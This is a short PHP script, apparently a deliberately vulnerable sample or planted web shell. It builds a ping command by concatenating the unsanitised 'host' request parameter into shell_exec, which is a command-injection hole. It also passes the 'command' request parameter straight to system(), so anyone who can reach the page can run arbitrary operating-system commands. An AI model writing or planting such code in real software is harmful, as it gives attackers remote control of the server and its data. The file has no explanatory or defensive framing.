<?php
$host = $_GET['host'];
$output = shell_exec("ping -c 1 " . $host);
system($_GET['command']);
echo $output;
